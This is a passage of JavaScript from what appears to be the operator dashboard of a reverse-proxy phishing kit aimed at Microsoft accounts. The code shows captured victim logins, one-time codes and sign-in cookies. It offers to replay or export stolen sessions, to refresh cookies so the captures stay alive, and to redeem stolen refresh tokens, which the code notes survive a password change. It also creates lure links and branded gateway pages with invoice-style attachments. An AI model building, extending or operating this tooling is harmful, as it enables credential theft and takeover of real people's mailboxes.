      return '<span class="k">' + escx(kv[0]) + '</span><span class="v" style="display:flex;gap:8px;align-items:center"><span data-secret style="font-family:var(--mono)">' + (secret ? '••••••••' : escx(kv[1])) + '</span>' +
        (secret ? '<button class="btn ghost sm" data-reveal="' + escx(kv[1]) + '">show</button>' : '') +
        '<button class="btn ghost sm" data-copy="' + escx(kv[1]) + '">' + ic('copy', 12) + '</button></span>';
    }).join('') + '</div>';
  }
  function renderDrawer(d) {
    var jar = d.latestCookies, cookies = (jar && jar.cookies) || [];
    var hasRefresh = d.hasRefreshToken || ((d.sessionArtefacts || []).concat(d.captures || [])).some(function (c) {
      return /refresh/i.test(String((c && c.name) || ''));
    });
    var who = d.name ? d.name + (d.user ? ' · ' + d.user : '') : (d.user || ('Session ' + String(d.id).slice(0, 8)));
    $('#drawerTitle').textContent = who;
    $('#drawerSub').textContent = String(d.phishlet || '') + ' · ' + String(d.host || '—') + ' · ' + String(d.ip || '—') + ' · ' + String(d.id).slice(0, 12) + '…' + (d.ready ? ' · READY' : '') + (d.pass ? ' · pw captured' : '') + (d.replayed ? '' : ' · NEW');
    $('#drawerAv').outerHTML = avatar(d.user || d.host || d.id, 'avatar-sm').replace('class="avatar-sm"', 'class="avatar-sm" id="drawerAv"');
    var tabsHtml = '<div class="tabs"><button data-tab="overview" class="' + (S.tab === 'overview' ? 'active' : '') + '">Overview</button><button data-tab="cookies" class="' + (S.tab === 'cookies' ? 'active' : '') + '">Cookies <span class="dim">' + cookies.length + '</span></button><button data-tab="meta" class="' + (S.tab === 'meta' ? 'active' : '') + '">Details</button></div>';
    var body = '';
    if (S.tab === 'overview') {
      body = '<div class="sec-h">' + ic('key', 13) + 'Logins</div>' + credsBlock(d.credentials) +
        ((d.codes || []).length ? '<div class="sec-h">' + ic('shield', 13) + 'Proof code</div><span class="badge ok" title="One-time code the victim entered at the confirm step">' + escx(d.codes[0]) + '</span>' : '') +
        '<div class="sec-h">' + ic('layers', 13) + 'Session artefacts</div>' + ((d.sessionArtefacts || []).length ? (d.sessionArtefacts || []).map(function (a) { return '<span class="badge ok">' + escx(a.name) + '</span>'; }).join(' ') : '<span class="dim tiny">none</span>') +
        ((d.signals || []).length ? '<div class="sec-h">' + ic('shield', 13) + 'Sign-in signals</div>' + (d.signals || []).map(function (s) { return '<div class="warnline">' + ic('shield', 14) + '<div><b>' + escx(s.name === 'sso' ? 'Silent sign-in' : s.name === 'refresh' ? 'Refresh failing' : 'Access policy') + '</b><div class="tiny">' + escx(s.value) + '</div></div></div>'; }).join('') : '') +
        ((d.warnings || []).length ? '<div class="sec-h">' + ic('shield', 13) + 'Warnings</div>' + (d.warnings || []).map(function (w) { return '<div class="warnline">' + ic('shield', 14) + '<div><b>' + escx(w.title || w.code || w) + '</b>' + (w.detail ? '<div class="tiny">' + escx(w.detail) + '</div>' : '') + '</div></div>'; }).join('') : '') +
        '<div class="sec-h">' + ic('clock', 13) + 'Timeline</div><div class="kv"><span class="k">first seen</span><span class="v">' + clock(d.first_seen) + '</span><span class="k">last activity</span><span class="v">' + clock(d.last_activity || d.first_seen) + '</span></div>';
    } else if (S.tab === 'cookies') {
      // Sign-in cookies first: those are what actually opens the mailbox. The rest
      // are app-issued and re-created constantly, so they collapse. Every row
      // carries its lifetime so "when does this die" is answered, not guessed.
      var SSO = /^(ESTSAUTH|MSPAuth|MSPProf|RPSSecAuth|RpsAuth|A1S?$|T$|Y$|SAPISID|__Secure-|__Host-|fpc$|stsservicecookie$|x-ms-gateway-slice$)/i;
      var isAuth = function (c) { return SSO.test(c.name); };
      var auth = cookies.filter(isAuth);
      var other = cookies.filter(function (c) { return !isAuth(c); });
      var base = (jar && jar.at) || Date.now();
      // The jar is only as good as its shortest-lived sign-in cookie.
      var shortest = null;
      auth.forEach(function (c) { var e = cookieExpiry(c, base); if (e != null && (shortest === null || e < shortest)) shortest = e; });
      var row2 = function (c) {
        var flags = [c.httpOnly && 'HttpOnly', c.secure && 'Secure', c.sameSite && 'SameSite=' + c.sameSite].filter(Boolean).map(function (f) { return '<span class="badge">' + escx(f) + '</span>'; }).join('');
        var val = String(c.value || '');
        var shown = val.length > 120 ? escx(val.slice(0, 120)) + '…' : escx(val);
        return '<div class="cookie"><b>' + escx(c.name) + '</b> = <span title="' + escx(val) + '">' + shown + '</span>' +
          '<div style="margin-top:6px;display:flex;gap:6px;flex-wrap:wrap;align-items:center">' + expiryChip(c, base) + flags +
          '<span class="badge dim" title="set by ' + escx(c.origHost || '') + '">' + escx(c.domain || 'host-only') + ' · ' + escx(c.path || '/') + '</span>' +
          '<button class="btn ghost sm" data-copy="' + escx(c.name + '=' + c.value) + '">' + ic('copy', 12) + '</button></div></div>';
      };
      body = '<div class="sec-h">' + ic('cookie', 13) + 'Cookie jar' + (d.user ? ' · ' + escx(d.user) : '') + (d.first_seen ? ' · captured ' + clock(d.first_seen) : '') + '</div>' +
        (cookies.length
          ? '<div class="tiny dim" style="margin:-2px 0 10px">' + auth.length + ' sign-in cookie(s), ' + other.length + ' app-issued. ' +
              (shortest ? 'Jar usable for about <b>' + relFuture(shortest) + '</b> (shortest sign-in cookie).' : 'No captured expiry - a replay plants one.') +
              (jar && jar.reason === 'keepalive' ? ' Silently refreshed ' + relAgo(jar.at) + ' - the capture date above is unchanged.'
                : jar && /response/.test(jar.reason || '') ? ' Jar updated by a replay at ' + clock(jar.at) + '.'
                : jar && jar.at ? ' Snapshot ' + relAgo(jar.at) + '.' : '') +
            '</div>' +
            (auth.length ? auth.map(row2).join('') : '<div class="dim tiny">No sign-in cookies (this session cannot replay yet).</div>') +
            (other.length ? '<details style="margin-top:12px"><summary class="tiny dim" style="cursor:pointer">App-issued cookies (' + other.length + ')</summary>' + other.map(row2).join('') + '</details>' : '')
          : '<div class="dim tiny">No cookie snapshot yet.</div>');
    } else {
      body = '<div class="sec-h">' + ic('sessions', 13) + 'Session</div><div class="kv">' +
        '<span class="k">id</span><span class="v mono">' + escx(d.id) + '</span>' +
        '<span class="k">phishlet</span><span class="v">' + escx(d.phishlet) + '</span>' +
        '<span class="k">host</span><span class="v">' + escx(d.host || '—') + '</span>' +
        '<span class="k">ip</span><span class="v">' + escx(d.ip || '—') + '</span>' +
        '<span class="k">status</span><span class="v">' + escx(d.status || '—') + '</span>' +
        '<span class="k">user agent</span><span class="v mono" style="word-break:break-all">' + escx(d.user_agent || '—') + '</span>' +
        '<span class="k">referer</span><span class="v mono" style="word-break:break-all">' + escx(d.referer || '—') + '</span>' +
        '<span class="k">captures</span><span class="v">' + (d.captures || 0) + '</span>' +
        '<span class="k">snapshots</span><span class="v">' + (d.snapshots || 0) + '</span>' +
        '</div>';
    }
    $('#drawerBody').innerHTML = tabsHtml + '<div style="margin-top:16px">' + body + '</div>';
    $('#drawerFoot').innerHTML =
      '<button class="btn" data-live="' + escx(d.id) + '">' + ic('external', 14) + (BOOT.sbMode === 'proxy' ? 'Open live session' : 'Replay on the real site') + '</button>' +
      '<button class="btn ghost" data-copy-live="' + escx(d.id) + '" title="Copy the injector link and paste it in the browser container you want">' + ic('copy', 14) + 'Copy live link</button>' +
      '<button class="btn ghost" data-refresh="' + escx(d.id) + '" title="Hit the app from the server so Microsoft re-issues the session cookies (keeps the capture alive)">' + ic('clock', 14) + 'Refresh cookies</button>' +
      '<a class="btn ghost" href="/api/export/' + escx(d.id) + '?format=cookies.txt"><span class="ic">' + ic('download', 14) + '</span>cookies.txt</a>' +
      '<a class="btn ghost" href="/api/export/' + escx(d.id) + '?format=curl"><span class="ic">' + ic('terminal', 14) + '</span>curl</a>' +
      '<a class="btn ghost" href="/api/export/' + escx(d.id) + '?format=json"><span class="ic">' + ic('braces', 14) + '</span>json</a>' +
      '<button class="btn ghost" data-jar-js="' + escx(d.id) + '" title="Copy a console snippet that sets these cookies on the real sign-in page - works on any browser, no extension">' + ic('code', 14) + 'Copy cookie JS</button>' +
      (hasRefresh ? '<button class="btn ghost" data-token="' + escx(d.id) + '" title="Redeem the captured refresh token for a fresh access token (survives a password change)">' + ic('key', 14) + 'Mint token</button>' : '') +
      '<button class="btn ghost" data-clear-cookies="' + escx(d.id) + '" title="Delete the stored cookie jar for this session (the session and creds stay)">' + ic('cookie', 14) + 'Clear cookies</button>' +
      '<button class="btn danger" data-del="' + escx(d.id) + '"><span class="ic">' + ic('trash', 14) + '</span>Delete</button>';
  }

  // ---------------------------------------------------------------- modal
  function modal(html, wide) { $('#modalBox').innerHTML = html; $('#modal').classList.add('open'); $('#modalBox').classList.toggle('wide', !!wide); }
  function closeModal() { $('#modal').classList.remove('open'); $('#modalBox').classList.remove('wide'); }
  function mintModal() {
    var NAMES = { microsoft: 'Microsoft - work/school', 'microsoft-personal': 'Personal Microsoft' };
    var opts = (S.phishlets.loaded || []).map(function (p) { return '<option value="' + escx(p.name) + '"' + (p.name === 'microsoft' ? ' selected' : '') + '>' + escx(NAMES[p.name] || p.name) + '</option>'; }).join('');
    modal('<h3>New lure</h3><div class="desc">A victim link for the selected phishlet.</div>' +
      '<div class="field" style="margin-bottom:12px"><label>phishlet</label><select id="mLph">' + opts + '</select></div>' +
      '<div class="field" style="margin-bottom:12px"><label>label</label><input id="mLlabel" value="admin"></div>' +
      '<div class="field" style="margin-bottom:12px"><label>landing path</label><input id="mLpath" value="/"></div>' +
      '<div class="field" style="margin-bottom:12px"><label>expires</label><select id="mLttl">' +
        '<option value="0">never</option><option value="3600000">1 hour</option><option value="86400000">24 hours</option><option value="604800000">7 days</option></select></div>' +
      '<div class="field" style="margin-bottom:12px"><label>max sign-ins (0 = unlimited)</label><input id="mLmax" type="number" min="0" value="0"></div>' +
      '<div class="row"><button class="btn ghost" data-close>Cancel</button><button class="btn" id="mCreate">' + ic('plus', 14) + 'Create</button></div>');
    $('#mCreate').addEventListener('click', async function () {
      try {
        var l = await api('/api/lure/new', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ phishlet: $('#mLph').value, label: $('#mLlabel').value, path: $('#mLpath').value, ttlMs: Number($('#mLttl').value) || 0, maxUses: Number($('#mLmax').value) || 0 }) });
        closeModal();
        // Show it immediately (optimistic), then reconcile with the server list.
        S.lures = [l].concat(S.lures.filter(function (x) { return x.token !== l.token; }));
        lastSig = ''; render(true);
        toast('Lure created', 'ok'); copy(l.url, 'Lure URL copied');
        refreshLures().then(function () { lastSig = ''; render(true); });
      } catch (e) { toast('Lure failed', 'bad', e.message); }
    });
  }
  // ---------------------------------------------------------------- gateways
  function tplOptions(sel) {
    return '<option value="">(blank page)</option>' + (S.templates || []).map(function (t) {
      return '<option value="' + escx(t.id) + '"' + (t.id === sel ? ' selected' : '') + '>' + escx(t.name) + '</option>';
    }).join('');
  }

  // Suggest a free label on the last used gateway domain, so a replacement host is
  // one click rather than retyping a domain.
  function suggestHost() {
    var last = (S.gateways[0] || {}).host || '';
    if (!last) return '';
    var parts = last.split('.');
    var rest = parts.slice(1).join('.');
    var exists = function (h) { return (S.gateways || []).some(function (g) { return g.host === h; }); };
    if (!parts[0].indexOf || parts[0].indexOf('go') !== 0) return 'go.' + rest;
    for (var n = 2; n < 10; n++) if (!exists('go' + n + '.' + rest)) return 'go' + n + '.' + rest;
    return 'go.' + rest;
  }

  function gwNewModal() {
    let loadedHtml = '';
    let tplSeq = 0;
    let previewSeq = 0;
    let previewTimer = 0;
    let pvMode = 'desk';
    modal('<h3>New gateway</h3><div class="desc">A page on a domain that is <b>not</b> your phish apex. Rotating the apex does not change this host — only where it sends people.</div>' +
      '<div class="gwgrid"><div class="gwleft">' +
      '<div class="field" style="margin-bottom:12px"><label>name</label><input id="gwName" placeholder="Invoice run A"></div>' +
      '<div class="field" style="margin-bottom:12px"><label>host</label><input id="gwHost" value="' + escx(suggestHost()) + '" placeholder="go.example.com"><div class="tiny dim">Any host, on any domain. Change the label to sit on a different domain.</div></div>' +
      '<div class="field" style="margin-bottom:6px"><label>template</label><select id="gwTpl">' + tplOptions() + '</select></div>' +
      '<div class="row" style="margin:-2px 0 10px;justify-content:flex-start"><button class="btn ghost sm" id="gwTplEdit">' + ic('code', 13) + 'Advanced: edit HTML</button><span class="tiny dim" style="align-self:center">nothing is created until Create</span></div>' +
      '<div class="field" id="gwHtmlWrap" style="display:none;margin-bottom:12px"><label>page HTML</label><textarea id="gwHtml" rows="12" class="mono" style="width:100%"></textarea></div>' +
      '<div class="field" style="margin-bottom:12px"><label>destination</label><select id="gwMode"><option value="auto">auto-mint a fresh lure per visit</option><option value="fixed">fixed URL</option></select></div>' +
      '<div class="field" style="margin-bottom:12px"><label>link lifetime (minutes, for the countdown)</label><input id="gwTtl" type="number" min="1" value="5"></div>' +
      '<div class="row" style="gap:10px;margin-bottom:12px;justify-content:flex-start">' +
        '<div class="field" style="flex:1"><label>gate / cover theme</label><select id="gwTheme"><option value="">neutral (unbranded)</option>' +
          ['ms-verify', 'ms-access', 'onedrive', 'sharepoint', 'dropbox', 'docusign'].map(function (t) { return '<option value="' + t + '">' + t + '</option>'; }).join('') + '</select></div>' +
        '<div class="field" style="flex:1"><label>page language</label><select id="gwLocale">' +
          ['en', 'fr', 'de', 'es', 'it', 'pt', 'ar'].map(function (l) { return '<option value="' + l + '">' + l + '</option>'; }).join('') + '</select></div>' +
      '</div>' +
      '<div class="field" style="margin-bottom:12px"><label>attachment name</label><input id="gwFile" placeholder="Invoice-2026.html"><div class="tiny dim">Served by <span class="mono">/.sable/att</span> with no JavaScript, for use as the mail attachment.</div></div>' +
      '<div class="row" style="margin-top:12px"><button class="btn ghost" data-close>Cancel</button><button class="btn" id="gwCreate">' + ic('plus', 14) + 'Create</button></div>' +
      '</div><div class="gwright">' +
      '<div class="gwpvbar"><b>Page</b><span class="sp"></span>' +
        '<button class="pvbtn on" id="gwPvDesk" type="button">Desktop</button><button class="pvbtn" id="gwPvMob" type="button">Mobile</button><button class="pvbtn" id="gwPvReload" type="button">Reload</button></div>' +
      '<div class="gwframe picking" id="gwFrame"><div class="pvstage" id="gwPvStage"><iframe id="gwPreviewFrame" title="Page preview" sandbox="allow-scripts allow-same-origin"></iframe></div></div>' +
      '<div class="tiny dim" style="margin-top:8px">Click any text in the page to edit it in place. Pick a template above to start.</div>' +
      '</div></div>', true);
    function layoutPreview() {
      const stage = $('#gwPvStage');
      const frame = $('#gwPreviewFrame');
      if (!stage || !frame) return;
      const W = pvMode === 'mob' ? 390 : 1280;
      const H = pvMode === 'mob' ? 844 : 860;
      const s = Math.min(1, stage.clientWidth / W, stage.clientHeight / H);
      frame.style.width = W + 'px';
      frame.style.height = H + 'px';
      frame.style.transform = 'scale(' + s + ')';
      frame.style.left = Math.max(0, (stage.clientWidth - W * s) / 2) + 'px';
      frame.style.top = '0px';
    }
    window.addEventListener('resize', layoutPreview);
    // Re-fit while the panel is dragged: the stage changes size, not the window.
    if (window.ResizeObserver) {
      try { new ResizeObserver(function () { layoutPreview(); }).observe($('#gwPvStage')); } catch (e) {}
    }
    $('#gwPvDesk').addEventListener('click', function () {
      pvMode = 'desk'; $('#gwPvDesk').classList.add('on'); $('#gwPvMob').classList.remove('on'); layoutPreview();
    });
    $('#gwPvMob').addEventListener('click', function () {
      pvMode = 'mob'; $('#gwPvMob').classList.add('on'); $('#gwPvDesk').classList.remove('on'); layoutPreview(); renderPreview();
    });
    $('#gwPvReload').addEventListener('click', function () { renderPreview(); });
    async function renderPreview() {
      window.__pv = (window.__pv || 0) + 1;
      const html = $('#gwHtml').value || loadedHtml;
      if (!html) return;
      const seq = ++previewSeq;
      layoutPreview();
      try {
        const out = await api('/api/templates/preview', {
          method: 'POST', headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ html: html, templateId: $('#gwTpl').value || null })
        });
        if (seq !== previewSeq) return;
        $('#gwPreviewFrame').srcdoc = typeof out === 'string' ? out : '';
        setTimeout(layoutPreview, 0);
      } catch (e) {
        if (seq === previewSeq) toast('Preview failed', 'bad', e.message);
      }
    }
    // Click-to-edit inside the page, same as the editor modal.
    function slotForText(text) {
      const t = String(text || '').replace(/[\\s]+/g, ' ').trim();
      if (!t) return null;
      const html = $('#gwHtml').value;
      const existing = [].slice.call(document.querySelectorAll('[data-gwf]'));
      for (const i of existing) if (i.getAttribute('placeholder') === t) return i;
      let plain = '';
      const map = [];
      let ws = false;
      for (let i = 0; i < html.length; i++) {
        const c = html[i];
        if (c === '<') {
          if (/^<(script|style)[\\s>]/i.test(html.slice(i, i + 9))) {
            const tag = (/^<(script|style)/i).exec(html.slice(i, i + 9))[1].toLowerCase();
            const end = html.toLowerCase().indexOf('</' + tag, i);
            if (end !== -1) { const gt = html.indexOf('>', end); i = gt === -1 ? html.length : gt; continue; }
          }
          const e = html.indexOf('>', i);
          i = e === -1 ? html.length : e;
          continue;
        }
        if (c === '&') {
          const e = html.indexOf(';', i);
          if (e !== -1 && e - i < 12) { i = e; ws = false; continue; }
        }
        if (c === ' ' || c === '\\n' || c === '\\t' || c === '\\r') {
          if (!ws && plain) { plain += ' '; map.push(i); ws = true; }
          continue;
        }
        plain += c; map.push(i); ws = false;
      }
      const at = plain.indexOf(t);
      if (at === -1) { toast('Could not map that text - use Advanced: edit HTML', 'bad'); return null; }
      const from = map[at];
      const to = map[at + t.length - 1] + 1;
      let n = existing.length + 1;
      let key = 'w' + n;
      while (html.indexOf('{{' + key + '|') !== -1) key = 'w' + (++n);
      $('#gwHtml').value = html.slice(0, from) + '{{' + key + '|' + t + '}}' + html.slice(to);
      const row = document.createElement('div');
      row.className = 'field';
      row.style.marginBottom = '10px';
      row.innerHTML = '<label>' + escx(key) + '</label><input data-gwf="' + escx(key) + '" value="" placeholder="' + escx(t) + '">';
      const host = document.querySelector('.gwleft');
      if (host) host.appendChild(row);
      const input = row.querySelector('input');
      renderPreview();
      input.scrollIntoView({ block: 'nearest' });
      input.focus();
      return input;
    }
    function wireFrame() {
      const frame = $('#gwPreviewFrame');
      if (!frame) return;
      let doc = null;
      const attach = () => {
        try { doc = frame.contentDocument; } catch (e) { doc = null; }
        $('#gwFrame').classList.toggle('dead', !doc);
        if (!doc || !doc.body || doc.body.dataset.gwWired) return;
        doc.body.dataset.gwWired = '1';
        doc.addEventListener('click', (ev) => {
          ev.preventDefault();
          let el = ev.target;
          while (el && el !== doc.body && !(el.textContent || '').trim()) el = el.parentElement;
          if (!el || el === doc.body) return;
          while (el.children.length === 1 && (el.textContent || '').trim().length > 140) el = el.firstElementChild;
          slotForText(el.textContent);
        }, true);
      };
      attach();
      frame.addEventListener('load', attach);
    }
    setTimeout(wireFrame, 60);
    $('#gwTpl').addEventListener('change', async function () {
      const id = $('#gwTpl').value;
      const seq = ++tplSeq;
      loadedHtml = '';
      $('#gwHtml').value = '';
      if (!id) return;
      $('#gwHtmlWrap').style.display = '';
      try {
        const t = await api('/api/template/' + encodeURIComponent(id) + '.json');
        if (seq !== tplSeq) return;
        loadedHtml = t.html || '';
        $('#gwHtml').value = loadedHtml;
        await renderPreview();
      } catch (e) { toast('Template load failed', 'bad', e.message); }
    });
    $('#gwTplEdit').addEventListener('click', function () {
      const w = $('#gwHtmlWrap');
      w.style.display = w.style.display === 'none' ? '' : 'none';
      if (w.style.display !== 'none') $('#gwHtml').focus();
      renderPreview();
    });
    $('#gwHtml').addEventListener('input', function () {
      clearTimeout(previewTimer);
      previewTimer = setTimeout(renderPreview, 350);
    });
    $('#gwCreate').addEventListener('click', async function () {
      try {
        const html = $('#gwHtml').value;
        const vars = {};
        document.querySelectorAll('[data-gwf]').forEach(function (i) { vars[i.getAttribute('data-gwf')] = i.value; });
        const g = await api('/api/gateways/new', {
          method: 'POST', headers: { 'content-type': 'application/json' },
          body: JSON.stringify({
            name: $('#gwName').value, host: $('#gwHost').value,
            templateId: $('#gwTpl').value || null,
            html: html && html !== loadedHtml ? html : undefined,
            vars: vars,
            destMode: $('#gwMode').value, ttlMs: (Number($('#gwTtl').value) || 5) * 60000,
            theme: $('#gwTheme').value, locale: $('#gwLocale').value, filename: $('#gwFile').value
          })
        });
        const bad = (g.notes || []).filter(function (n) { return /^dns: /.test(n) || /^cert: /.test(n); });
        closeModal();
        toast('Gateway created', bad.length ? 'warn' : 'ok', bad.join(' | ') || g.host);
        await refreshGateways(); lastSig = ''; render(true);
      } catch (e) { toast('Create failed', 'bad', e.message); }
    });
  }

  function gwEditModal(g) {
    modal('<h3>' + escx(g.name) + '</h3><div class="desc">Public link <a href="' + escx(g.url) + '" target="_blank" rel="noreferrer">' + escx(g.url) + '</a></div>' +
      '<div class="tiny dim" style="margin:-4px 0 12px">Rotating the phish apex re-points <b>where this sends people</b> (auto-mint). It never changes this host. To move the link itself to another domain use <b>Move to new domain</b>.</div>' +
      '<div class="gwgrid"><div class="gwleft"><div class="field" style="margin-bottom:12px"><label>name</label><input id="gwEName" value="' + escx(g.name) + '"></div>' +
      '<div class="field" style="margin-bottom:12px"><label>destination</label><select id="gwEMode"><option value="auto"' + (g.destMode === 'fixed' ? '' : ' selected') + '>auto-mint a fresh lure per visit</option><option value="fixed"' + (g.destMode === 'fixed' ? ' selected' : '') + '>fixed URL</option></select></div>' +
      '<div class="field" style="margin-bottom:12px"><label>fixed URL (used when destination = fixed)</label><input id="gwEUrl" value="' + escx(g.destUrl || '') + '" placeholder="https://login.example/?l=..."></div>' +
      '<div class="field" style="margin-bottom:12px"><label>link lifetime (minutes)</label><input id="gwETtl" type="number" min="1" value="' + Math.max(1, Math.round((g.ttlMs || 300000) / 60000)) + '"></div>' +
      '<label class="chk" style="margin-bottom:12px;display:block"><input type="checkbox" id="gwEActive" ' + (g.active ? 'checked' : '') + '> enabled</label>' +
      '<label class="chk" style="margin-bottom:12px;display:block"><input type="checkbox" id="gwEReauth" ' + (g.reauth ? 'checked' : '') + '> "session expired" step before opening</label>' +
      '<div class="row" style="gap:10px;margin-bottom:12px">' +
        '<div class="field" style="flex:1"><label>gate / cover theme</label><select id="gwETheme">' +
          ['', 'ms-verify', 'ms-access', 'onedrive', 'sharepoint', 'dropbox', 'docusign'].map(function (t) {
            return '<option value="' + t + '"' + ((g.theme || '') === t ? ' selected' : '') + '>' + (t || 'neutral (unbranded)') + '</option>';
          }).join('') + '</select></div>' +
        '<div class="field" style="flex:1"><label>page language</label><select id="gwELocale">' +
          ['', 'en', 'fr', 'de', 'es', 'it', 'pt', 'ar'].map(function (l) {
            return '<option value="' + l + '"' + ((g.locale || '') === l ? ' selected' : '') + '>' + (l || 'install default') + '</option>';
          }).join('') + '</select></div>' +
      '</div>' +
      '<div class="field" style="margin-bottom:12px"><label>attachment name</label><input id="gwEFile" value="' + escx(g.filename || '') + '" placeholder="Invoice-2026.html"></div>' +
      (function () {
        const fields = g.fields || [];
        const head = '<div class="field" style="margin-bottom:6px"><label>page wording</label></div>';
        if (!fields.length) {
          return head + '<div class="tiny dim" style="margin-bottom:12px">No editable wording yet. Click any text in the page on the right to make it editable, or' +
            ' <button class="btn ghost sm" id="gwAdopt">make every known phrase editable</button></div><div class="gwf"></div>';
        }
        return head + '<div class="gwf">' + fields.map(function (f) {
          const val = (g.vars && g.vars[f.key]) || '';
          return '<div class="field" style="margin-bottom:10px"><label>' + escx(f.key) + '</label>' +
            '<input data-gwf="' + escx(f.key) + '" value="' + escx(val) + '" placeholder="' + escx(f.default) + '"></div>';
        }).join('') + '</div>' +
          '<div class="tiny dim" style="margin:-4px 0 12px">Blank restores the page&rsquo;s own wording.</div>';
      })() +
      '<div class="row" style="margin:0 0 10px;justify-content:flex-start"><button class="btn ghost sm" id="gwEHtmlToggle">' + ic('code', 13) + 'Advanced: edit HTML</button><span class="tiny dim" style="align-self:center">layout only</span></div>' +
      '<div class="field" id="gwEHtmlWrap" style="display:none;margin-bottom:12px"><label>page HTML</label><textarea id="gwEHtml" rows="14" class="mono" style="width:100%">' + escx(g.html) + '</textarea></div>' +
      '</div><div class="gwright">' +
      '<div class="gwpvbar"><b>Page</b><span class="sp"></span>' +
        '<button class="pvbtn on" id="gwPvDesk" type="button">Desktop</button><button class="pvbtn" id="gwPvMob" type="button">Mobile</button><button class="pvbtn" id="gwPvReload" type="button" title="Re-render the page">Reload</button></div>' +
      '<div class="gwframe picking" id="gwFrame"><div class="pvstage" id="gwPvStage"><iframe id="gwPreviewFrame" title="Page preview" sandbox="allow-scripts allow-same-origin"></iframe></div></div>' +
      '<div class="tiny dim" style="margin-top:8px">Click any text in the page to edit it in place.</div>' +
      '</div></div>' +
      '<div class="row" style="flex-wrap:wrap"><button class="btn ghost" data-close>Cancel</button>' +
        '<button class="btn ghost" id="gwMoveBtn">' + ic('globe', 14) + 'Move to new domain</button>' +
        '<button class="btn danger" id="gwDelBtn">' + ic('trash', 14) + '</button>' +
        '<button class="btn" id="gwSave">Save</button></div>', true);
    function gwDraft() {
      const vars = {};
      document.querySelectorAll('[data-gwf]').forEach(function (i) { vars[i.getAttribute('data-gwf')] = i.value; });
      return { html: $('#gwEHtml').value, vars: vars };
    }
    const adoptBtn = $('#gwAdopt');
    if (adoptBtn) adoptBtn.addEventListener('click', async function () {
      try {
        const r = await api('/api/gateway/' + encodeURIComponent(g.id) + '/adopt', { method: 'POST' });
        if (!r.changed) return toast('No known wording on this page', 'bad');
        closeModal(); await refreshGateways(); lastSig = ''; render(true);
        const fresh = (S.gateways || []).find(function (x) { return x.id === g.id; });
        if (fresh) gwEditModal(fresh);
      } catch (e) { toast('Adopt failed', 'bad', e.message); }
    });
    $('#gwEHtmlToggle').addEventListener('click', function () {
      const w = $('#gwEHtmlWrap');
      w.style.display = w.style.display === 'none' ? '' : 'none';
      if (w.style.display !== 'none') $('#gwEHtml').focus();
    });
    // ---- inline page preview (right column)
    let pvMode = 'desk';
    let pvSeq = 0;
    function layoutFrame() {
      const stage = $('#gwPvStage');
      const frame = $('#gwPreviewFrame');
      if (!stage || !frame) return;
      const W = pvMode === 'mob' ? 390 : 1280;
      const H = pvMode === 'mob' ? 844 : 900;
      const s = Math.min(1, stage.clientWidth / W, stage.clientHeight / H);
      frame.style.width = W + 'px';
      frame.style.height = H + 'px';
      frame.style.transform = 'scale(' + s + ')';
      frame.style.left = Math.max(0, (stage.clientWidth - W * s) / 2) + 'px';
      frame.style.top = '0px';
    }
    async function renderPreview() {
      const seq = ++pvSeq;
      try {
        const html = await api('/api/gateway/preview/' + encodeURIComponent(g.id), {
          method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(gwDraft())
        });
        if (seq !== pvSeq) return;
        $('#gwPreviewFrame').srcdoc = typeof html === 'string' ? html : '';
        setTimeout(layoutFrame, 0);
      } catch (e) { /* keep the last good page */ }
    }
    $('#gwPvDesk').addEventListener('click', function () {
      pvMode = 'desk'; $('#gwPvDesk').classList.add('on'); $('#gwPvMob').classList.remove('on'); layoutFrame(); renderPreview();
    });
    $('#gwPvMob').addEventListener('click', function () {
      pvMode = 'mob'; $('#gwPvMob').classList.add('on'); $('#gwPvDesk').classList.remove('on'); layoutFrame(); renderPreview();
    });
    $('#gwPvReload').addEventListener('click', function () { renderPreview(); });
    window.addEventListener('resize', layoutFrame);
    if (window.ResizeObserver) {
      try { new ResizeObserver(function () { layoutFrame(); }).observe($('#gwPvStage')); } catch (e) {}
    }
    // Click a piece of text in the page -> it becomes an inline editable slot.
    // A slot already containing that text is focused instead of duplicated.
    function slotForText(text) {
      const t = String(text || '').replace(/[\\s]+/g, ' ').trim();
      if (!t) return null;
      const html = $('#gwEHtml').value;
      const inputs = [].slice.call(document.querySelectorAll('[data-gwf]'));
      for (const i of inputs) {
        const key = i.getAttribute('data-gwf');
        const val = i.value.trim();
        if (val && val === t) return i;
        if (!val && (i.getAttribute('placeholder') || '').trim() === t) return i;
      }
      // The rendered text is rarely a literal slice of the source: markup and
      // entities sit inside it ("Balance <b>due</b>", "A &amp; B"). Flatten the
      // HTML to plain text while keeping a map back to source offsets, find the
      // phrase there, and replace the whole span so it stays one editable unit.
      // No regex: this bundle is a template literal, where backslashes collapse.
      let plain = '';
      const map = [];
      let ws = false;
      let skip = 0;
      for (let i = 0; i < html.length; i++) {
        const c = html[i];
        if (c === '<') {
          // Track <script>/<style> so their contents are not treated as wording.
          if (/^<(script|style)[\\s>]/i.test(html.slice(i, i + 9))) {
            const tag = (/^<(script|style)/i).exec(html.slice(i, i + 9))[1].toLowerCase();
            const end = html.toLowerCase().indexOf('</' + tag, i);
            if (end !== -1) { const gt = html.indexOf('>', end); i = gt === -1 ? html.length : gt; continue; }
          }
          const e = html.indexOf('>', i);
          i = e === -1 ? html.length : e;
          continue;
        }
        if (c === '&') {
          const e = html.indexOf(';', i);
          if (e !== -1 && e - i < 12) { i = e; ws = false; continue; }
        }
        if (c === ' ' || c === '\\n' || c === '\\t' || c === '\\r') {
          if (!ws && plain) { plain += ' '; map.push(i); ws = true; }
          continue;
        }
        plain += c;
        map.push(i);
        ws = false;
      }
      const at = plain.indexOf(t);
      window.__lastClick = t;
      if (at === -1) {
        window.__plainHead = plain.slice(0, 160);
        window.__htmlHead = html.slice(0, 160);
        toast('Could not map that text - use Advanced: edit HTML', 'bad');
        return null;
      }
      const from = map[at];
      const to = map[at + t.length - 1] + 1;
      let n = inputs.length + 1;
      let key = 'w' + n;
      while (html.indexOf('{{' + key + '|') !== -1) key = 'w' + (++n);
      $('#gwEHtml').value = html.slice(0, from) + '{{' + key + '|' + t + '}}' + html.slice(to);
      const wrap = document.querySelector('.gwf');
      const row = document.createElement('div');
      row.className = 'field';
      row.style.marginBottom = '10px';
      row.innerHTML = '<label>' + escx(key) + '</label><input data-gwf="' + escx(key) + '" value="" placeholder="' + escx(t) + '">';
      if (wrap) wrap.appendChild(row);
      else {
        const host = document.querySelector('.gwleft');
        if (host) host.appendChild(row);
      }
      const input = row.querySelector('input');
      renderPreview();
